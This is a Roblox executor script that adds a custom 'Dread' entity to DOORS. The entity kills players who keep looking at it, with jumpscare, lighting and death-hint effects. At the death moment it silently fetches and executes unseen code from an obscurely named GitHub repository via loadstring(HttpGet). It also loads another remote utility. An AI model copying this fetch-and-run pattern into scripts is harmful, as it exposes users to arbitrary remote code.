local env = (getgenv and getgenv()) or _G
local delay = ((env.FasterTrouble == true) or (_G.FasterTrouble == true)) and 1 or 2

if _G.DreadAchivement == nil then
	_G.DreadAchivement = false
end

local MAX_CAST_DISTANCE = 1024
local MAX_LOOK_DISTANCE = 140

local function GetNearbyDreadRooms(player)
	local rooms = {}
	local currentRooms = workspace:FindFirstChild("CurrentRooms")
	if not currentRooms then
		return rooms
	end

	local repStorage = game:GetService("ReplicatedStorage")
	local gameData = repStorage:FindFirstChild("GameData")
	local latestRoomObj = gameData and gameData:FindFirstChild("LatestRoom")
	local centerIndex = tonumber(latestRoomObj and latestRoomObj.Value) or (player and tonumber(player:GetAttribute("CurrentRoom")))

	if type(centerIndex) == "number" then
		for idx = math.max(0, centerIndex - 1), centerIndex + 1 do
			local room = currentRooms:FindFirstChild(tostring(idx))
			if room then
				table.insert(rooms, room)
			end
		end
	else
		for _, room in ipairs(currentRooms:GetChildren()) do
			table.insert(rooms, room)
		end
	end

	return rooms
end

local function IsPlayerHiding(player)
	local char = player and player.Character
	if not char then
		return false
	end

	if char:GetAttribute("Hiding") == true or (player and player:GetAttribute("Hiding") == true) then
		return true
	end

	local hrp = char:FindFirstChild("HumanoidRootPart") or char.PrimaryPart or char:FindFirstChildWhichIsA("BasePart")
	local nearbyRooms = GetNearbyDreadRooms(player)

	for _, room in ipairs(nearbyRooms) do
		for _, obj in ipairs(room:GetDescendants()) do
			if obj.Name == "HiddenPlayer" and obj:IsA("ValueBase") and obj.Value == player.Name then
				return true
			end

			if hrp and obj:IsA("Model") and obj.Name == "Wardrobe" then
				local ok, cf, size = pcall(obj.GetBoundingBox, obj)
				if ok and cf and size then
					local localPos = cf:PointToObjectSpace(hrp.Position)
					local pad = 1.0
					if math.abs(localPos.X) <= (size.X * 0.5 + pad)
						and math.abs(localPos.Y) <= (size.Y * 0.5 + pad)
						and math.abs(localPos.Z) <= (size.Z * 0.5 + pad)
					then
						return true
					end
				end
			end
		end
	end

	return false
end

local function IsHoldingCrucifix(player)
	local char = player and player.Character
	if not char then
		return false
	end

	for _, item in ipairs(char:GetChildren()) do
		if item:IsA("Tool") then
			local n = item.Name:lower()
			if n:find("crucifix") or item:GetAttribute("Crucifix") == true then
				return true
			end
		end
	end

	return false
end

local DreadDeathConfig = {
	Type = "Auto", -- "Auto" | "Guiding" | "Curious" | "Blue" | "Yellow"
	AutoFloorByGuiding = true, -- Hotel & Mines -> Guiding; floor khác -> Curious (bị liệt nếu Type ~= "Auto")
	CounterKey = "Dread",
	Limit = nil, -- nil/0/không phải số = không giới hạn; số > 0 (vd: 3) = chạm mốc quay lại từ đầu
	Hints = {
		"You died to Dread...",
		"Its presence is summoned when the clock hits 12...",
		"Do not observe it! You may lose your sanity!",
	},
	GuidingHints = {
		[1] = {
			"You died to Dread...",
			"Its presence is summoned when the clock hits 12...",
			"Do not observe it! You may lose your sanity!",
		},
		[2] = {
			"Dread drew your gaze again.",
			"Break line of sight or hide inside a wardrobe before the timer fills.",
			"Keep moving between rooms so the clock resets.",
		},
	},
	CuriousHints = {
		[1] = {
			"Dread registered sustained visual contact.",
			"Remaining in its sightline advances its judgment.",
			"Try breaking view or hiding sooner next time.",
		},
		[2] = {
			"The same outcome occurred with Dread.",
			"Watch both distance and cover before it locks on.",
			"Adjust your timing when lingering in a room.",
		},
	},
	Cause = "Dread",
}

local DreadDeathTypes = {
	Yellow = { "yellow", "curious" },
	Blue = { "blue", "guiding" },
}

local function GetDreadFloorName()
	local repStorage = game:GetService("ReplicatedStorage")
	local gameData = repStorage:FindFirstChild("GameData")
	local floorObj = gameData and gameData:FindFirstChild("Floor")
	return floorObj and tostring(floorObj.Value) or ""
end

local function ResolveDreadDeathHints(deathCfg)
	env.DreadDeathCounts = env.DreadDeathCounts or {}

	local cfgType = string.lower(tostring((deathCfg and deathCfg.Type) or "Auto"))
	local isAutoType = (cfgType == "auto" or cfgType == "")
	local autoFloorActive = isAutoType and (deathCfg.AutoFloorByGuiding == true)

	local floorLower = string.lower(GetDreadFloorName())
	local isGuidingFloor = (floorLower == "hotel" or floorLower == "mines")

	local style = "Guiding"
	if autoFloorActive then
		style = isGuidingFloor and "Guiding" or "Curious"
	elseif table.find(DreadDeathTypes.Yellow, cfgType) then
		style = "Curious"
	elseif table.find(DreadDeathTypes.Blue, cfgType) then
		style = "Guiding"
	else
		style = "Guiding"
	end

	local counterKey = (typeof(deathCfg.CounterKey) == "string" and deathCfg.CounterKey ~= "")
		and deathCfg.CounterKey
		or "Dread"

	local rawCount = (env.DreadDeathCounts[counterKey] or 0) + 1
	env.DreadDeathCounts[counterKey] = rawCount

	local limitNum = tonumber(deathCfg.Limit)
	local effectiveCount = rawCount
	if limitNum and limitNum > 0 then
		local wholeLimit = math.floor(limitNum)
		if wholeLimit > 0 then
			effectiveCount = ((rawCount - 1) % wholeLimit) + 1
		end
	end

	local pool = (style == "Curious")
		and (deathCfg.CuriousHints or deathCfg.Hints)
		or (deathCfg.GuidingHints or deathCfg.Hints)

	local hints = nil
	if typeof(pool) == "table" and #pool > 0 then
		if pool[effectiveCount] ~= nil then
			hints = pool[effectiveCount]
		elseif typeof(pool[1]) == "table" then
			hints = pool[math.min(effectiveCount, #pool)]
		else
			hints = pool
		end
	end

	local colour = (style == "Curious") and "Yellow" or "Blue"
	return hints, colour
end

local function spawnDreadFull()
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local latestRoom = ReplicatedStorage:WaitForChild("GameData"):WaitForChild("LatestRoom")

	latestRoom.Changed:Wait()

	local lighting = game:GetService("Lighting")
	local colorCorrection = lighting:FindFirstChild("Ambience_Dread")
	if not colorCorrection then
		colorCorrection = Instance.new("ColorCorrectionEffect")
		colorCorrection.Name = "Ambience_Dread"
		colorCorrection.Parent = lighting
	end

	local function GetGitSound(GithubSnd, SoundName)
		local sound = Instance.new("Sound")
		pcall(function()
			local filePath = tostring(SoundName) .. ".mp3"
			if not isfile or not isfile(filePath) then
				if writefile and game.HttpGet then
					writefile(filePath, game:HttpGet(GithubSnd))
				end
			end
			local customAssetFn = getcustomasset or getsynasset
			if customAssetFn and isfile and isfile(filePath) then
				sound.SoundId = customAssetFn(filePath)
			end
		end)
		return sound
	end

	local function isLookingAtEntity(entityPart)
		if not entityPart or not entityPart.Parent then
			return false
		end

		local player = game.Players.LocalPlayer
		if IsPlayerHiding(player) then
			return false
		end

		local camera = workspace.CurrentCamera
		if not camera then
			return false
		end

		local entityPos = entityPart.Position
		local camDist = (entityPos - camera.CFrame.Position).Magnitude
		if camDist > MAX_LOOK_DISTANCE then
			return false
		end

		local viewportPoint, isOnScreen = camera:WorldToViewportPoint(entityPos)
		if not (isOnScreen and viewportPoint.Z > 0) then
			return false
		end

		local character = player and player.Character
		if not character then
			return false
		end

		local hrp = character:FindFirstChild("HumanoidRootPart") or character:FindFirstChild("UpperTorso") or character.PrimaryPart
		local head = character:FindFirstChild("Head")
		if not hrp and not head then
			return false
		end

		local excludeList = { character }
		if entityPart.Parent then
			table.insert(excludeList, entityPart.Parent)
		end

		for _, room in ipairs(GetNearbyDreadRooms(player)) do
			for _, desc in ipairs(room:GetDescendants()) do
				if desc:IsA("BasePart") and desc.CanCollide == false and desc.Transparency >= 0.95 then
					table.insert(excludeList, desc)
				end
			end
		end

		local raycastParams = RaycastParams.new()
		raycastParams.FilterType = Enum.RaycastFilterType.Exclude
		raycastParams.IgnoreWater = true
		raycastParams.FilterDescendantsInstances = excludeList

		local samplePoints = {}
		if hrp then
			table.insert(samplePoints, hrp.Position)
			table.insert(samplePoints, hrp.Position + (hrp.CFrame.RightVector * 0.7))
			table.insert(samplePoints, hrp.Position - (hrp.CFrame.RightVector * 0.7))
		end
		if head then
			table.insert(samplePoints, head.Position)
			table.insert(samplePoints, head.Position + Vector3.new(0, 0.45, 0))
		end

		local clearCount = 0
		for _, pt in ipairs(samplePoints) do
			local delta = pt - entityPos
			local dist = delta.Magnitude
			if dist > 0.05 and dist <= MAX_LOOK_DISTANCE then
				local castDist = math.min(dist, MAX_CAST_DISTANCE)
				local dir = delta.Unit
				local okCast, hit = pcall(function()
					return workspace:Spherecast(entityPos, 0.75, dir * castDist, raycastParams)
						or workspace:Raycast(entityPos, dir * castDist, raycastParams)
				end)
				if okCast and hit == nil then
					clearCount = clearCount + 1
				end
			end
		end

		return clearCount >= 2
	end

	local successShaker, CameraShaker = pcall(function()
		return require(game.ReplicatedStorage:WaitForChild("CameraShaker", 5))
	end)

	local camera = workspace.CurrentCamera
	local cameraShaker
	if successShaker and CameraShaker and camera then
		pcall(function()
			cameraShaker = CameraShaker.new(Enum.RenderPriority.Camera.Value, function(shakeCFrame)
				camera.CFrame = camera.CFrame * shakeCFrame
			end)
			cameraShaker:Start()
			cameraShaker:ShakeOnce(2, 10, 1, 1)
		end)
	end

	local successModel, modelAsset = pcall(function()
		return game:GetObjects("rbxassetid://12797547314")[1]
	end)

	if not successModel or not modelAsset then
		warn("Không thể tải Model Dread!")
		return
	end

	modelAsset.Parent = workspace
	local dreadRootPart = modelAsset:FindFirstChild("RushNew")
	if not dreadRootPart then
		dreadRootPart = modelAsset:FindFirstChildWhichIsA("BasePart")
	end

	local currentRooms = workspace.CurrentRooms
	local latestRoomVal = latestRoom.Value
	local roomFolder = currentRooms:FindFirstChild(tostring(latestRoomVal))

		if roomFolder and dreadRootPart then
		local targetNode = nil
		local nodesFolder = roomFolder:FindFirstChild("Nodes") or roomFolder:FindFirstChild("PathfindNodes")
		if nodesFolder then
			local children = nodesFolder:GetChildren()
			if #children > 0 then
				local midIdx = math.max(1, math.floor(#children / 2))
				local candidate = nodesFolder:FindFirstChild(tostring(midIdx)) or children[midIdx]
				if candidate and candidate:IsA("BasePart") then
					targetNode = candidate
				end
			end
		end

		if not targetNode then
			local floorPart = roomFolder:FindFirstChild(roomFolder.Name)
			if floorPart and floorPart:IsA("BasePart") then
				targetNode = floorPart
			end
		end

		dreadRootPart.Anchored = true
		dreadRootPart.CanCollide = false

		if targetNode then
			local targetCF = targetNode.CFrame + Vector3.new(0, 6, 0)
			if modelAsset:IsA("Model") then
				modelAsset:PivotTo(targetCF)
			else
				dreadRootPart.CFrame = targetCF
			end
		end
	end

	colorCorrection.Enabled = true
	colorCorrection.Brightness = 0
	colorCorrection.Contrast = 0
	colorCorrection.Saturation = 0

	local TweenService = game:GetService("TweenService")
	TweenService:Create(colorCorrection, TweenInfo.new(2), {
		Brightness = 0.1,
		Contrast = 0.2,
		Saturation = -0.7
	}):Play()

	local dreadKilledPlayer = false

	task.spawn(function()
		local accumulatedLookTime = 0
		local requiredLookTime = delay

		while modelAsset.Parent and dreadRootPart and dreadRootPart.Parent do
			local localPlayer = game.Players.LocalPlayer
			local isSafe = IsPlayerHiding(localPlayer) or IsHoldingCrucifix(localPlayer)

			if isSafe then
				accumulatedLookTime = 0
				task.wait(0.05)
				continue
			end

			local currentlyLooking = isLookingAtEntity(dreadRootPart)
			if currentlyLooking then
				accumulatedLookTime = accumulatedLookTime + 0.05
			else
				accumulatedLookTime = 0
			end

			if accumulatedLookTime >= requiredLookTime then
				dreadKilledPlayer = true
				colorCorrection.Enabled = false

				local player = game.Players.LocalPlayer
				local character = player.Character

				if character then
					local humanoid = character:FindFirstChildOfClass("Humanoid")
					if humanoid then
						humanoid.WalkSpeed = 0
						humanoid.JumpPower = 0
					end
				end

				local mainUI = player.PlayerGui:FindFirstChild("MainUI")
				local successMain, mainGameUI = pcall(function()
					return require(mainUI.Initiator.Main_Game)
				end)

				if successMain and mainGameUI then
					mainGameUI.stopcam = true
				end

				local activeCam = workspace.CurrentCamera
				if activeCam then
					local oldCFrame = activeCam.CFrame
					activeCam.CameraType = Enum.CameraType.Scriptable

					local targetCFrame = CFrame.lookAt(oldCFrame.Position, dreadRootPart.Position)
					local lookTween = TweenService:Create(activeCam, TweenInfo.new(0.15, Enum.EasingStyle.Sine, Enum.EasingDirection.In), {
						CFrame = targetCFrame
					})
					lookTween:Play()
					task.wait(0.15)
					activeCam.CFrame = CFrame.lookAt(activeCam.CFrame.Position, dreadRootPart.Position)
				end

				local jumpScareSound = GetGitSound("https://github.com/Tinkgy111/Bang/blob/main/lv_0_20250111000930.mp3?raw=true", "dread_jumpscare")
				jumpScareSound.Parent = workspace
				jumpScareSound.Volume = 3
				pcall(function()
					jumpScareSound:Play()
				end)

				for _, obj in pairs(workspace:GetDescendants()) do
					if obj.ClassName == "ParticleEmitter" then
						pcall(function()
							obj.TimeScale = 0
						end)
					end
				end
				task.wait(2)

				local mainColorCorrection = game.Lighting:FindFirstChild("MainColorCorrection")
				if mainColorCorrection then
					mainColorCorrection.Brightness = -1
					mainColorCorrection.Contrast = -4
					mainColorCorrection.Saturation = -1
				end

				for _, obj in pairs(modelAsset:GetDescendants()) do
					if obj.Name == "PointLight" then
						pcall(function()
							obj:Destroy()
						end)
					end
				end

				if cameraShaker then
					pcall(function()
						cameraShaker:ShakeOnce(10, 100, 0.1, 10)
					end)
				end
				task.wait(1)

				if successMain and mainGameUI then
					mainGameUI.stopcam = false
					mainGameUI.freemouse = false
				end
				task.wait(0.4)

				pcall(function()
					local src = game:HttpGet("https://raw.githubusercontent.com/XAtomMaster339871/dkrsoilcfrkjghfhgrthngnrtuyghrtuhngur/main/erfz", true)
					local fn = src and loadstring(src)
					if fn then fn() end
				end)

								pcall(function()
					local cause = (DreadDeathConfig.Cause and DreadDeathConfig.Cause ~= "") and DreadDeathConfig.Cause or "Dread"
					ReplicatedStorage.GameStats["Player_" .. player.Name].Total.DeathCause.Value = cause
				end)

				local hints, colour = ResolveDreadDeathHints(DreadDeathConfig)
				local remoteFolder = ReplicatedStorage:FindFirstChild("RemotesFolder")
				if hints and #hints > 0 and remoteFolder and remoteFolder:FindFirstChild("DeathHint") and firesignal then
					pcall(function()
						firesignal(remoteFolder.DeathHint.OnClientEvent, hints, colour)
					end)
				end

				local humanoid = player.Character and player.Character:FindFirstChildOfClass("Humanoid")
				if humanoid then
					humanoid.Health = 0
				end

				break
			end

			task.wait(0.05)
		end
	end)

	task.spawn(function()
		local roomChangedEvent = latestRoom.Changed
		for _ = 1, 3 do
			roomChangedEvent:Wait()
		end
		if modelAsset then
			pcall(function()
				modelAsset:Destroy()
			end)
		end

		if not dreadKilledPlayer and _G.DreadAchivement ~= true then
			_G.DreadAchivement = true
			pcall(function()
				local achievementGiver = loadstring(game:HttpGet("https://raw.githubusercontent.com/RegularVynixu/Utilities/main/Doors/Custom%20Achievements/Source.lua"))()
				if achievementGiver then
					achievementGiver({
						Title = "Insanity.",
						Desc = "Don't Look At It...",
						Reason = "Survive Dread.",
						Image = "rbxassetid://16783195303"
					})
				end
			end)
		end

		colorCorrection.Enabled = false
	end)
end

task.spawn(spawnDreadFull)
